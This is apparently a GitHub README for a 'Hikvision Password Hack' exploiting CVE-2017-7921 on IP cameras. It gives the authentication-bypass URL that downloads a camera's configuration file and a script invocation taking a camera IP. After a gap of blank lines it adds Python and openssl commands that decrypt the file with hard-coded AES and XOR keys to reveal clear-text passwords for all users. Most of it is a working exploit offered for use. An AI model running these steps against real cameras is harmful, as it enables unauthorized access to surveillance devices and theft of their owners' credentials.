# Hikvision Password Hack
Exploits the CVE-2017-7921 vulnerability. Only works on semi-old firmwares like mine. On older firmwares you can use [hikvision-keygen](https://github.com/nnsee/hikvision-keygen)

## My device
- Model: DS-2CD2322WD-I
- Firmware version: V5.4.3

## ¿Your device is vulnerable?
Run on your browser search bar:
```
http://<camera_ip>/System/configurationFile?auth=YWRtaW46MTEK
```
For example:
```
http://192.168.0.14/System/configurationFile?auth=YWRtaW46MTEK
```
If a file is downloaded, is vulnerable.
## How to run the script
On Linux or Windows (with WSL)
```
python3 hack.py <camera_ip>
```
For example:
```
python3 hack.py 192.168.0.14
```
Now you have a "configuration_decrypted.bin" file and has to be read with:
```
strings configuration_decrypted.bin
```
Here you can find all the configuration, including the clear-text passwords for all users ;)















python3 - <<'PY'
from pathlib import Path

data = Path("configurationFile").read_bytes()
padding = (-len(data)) % 16

data += b'\x00' * padding

Path("configurationFile.padded").write_bytes(data)

print(f"Tamaño original: {len(data) - padding}")
print(f"Bytes añadidos: {padding}")
print(f"Tamaño preparado: {len(data)}")
PY

openssl enc -d -aes-128-ecb \
-in configurationFile.padded \
-out aes_decrypted.bin \
-K 279977f62f6cfd2d91cd75b889ce0c9a \
-nopad -nosalt

python3 - <<'PY'
from pathlib import Path

data = Path("aes_decrypted.bin").read_bytes().rstrip(b'\x00')
key = bytes.fromhex("738B5544")

result = bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

Path("configuration_decrypted.bin").write_bytes(result)

print(f"Descifrado completado: {len(result)} bytes")
PY
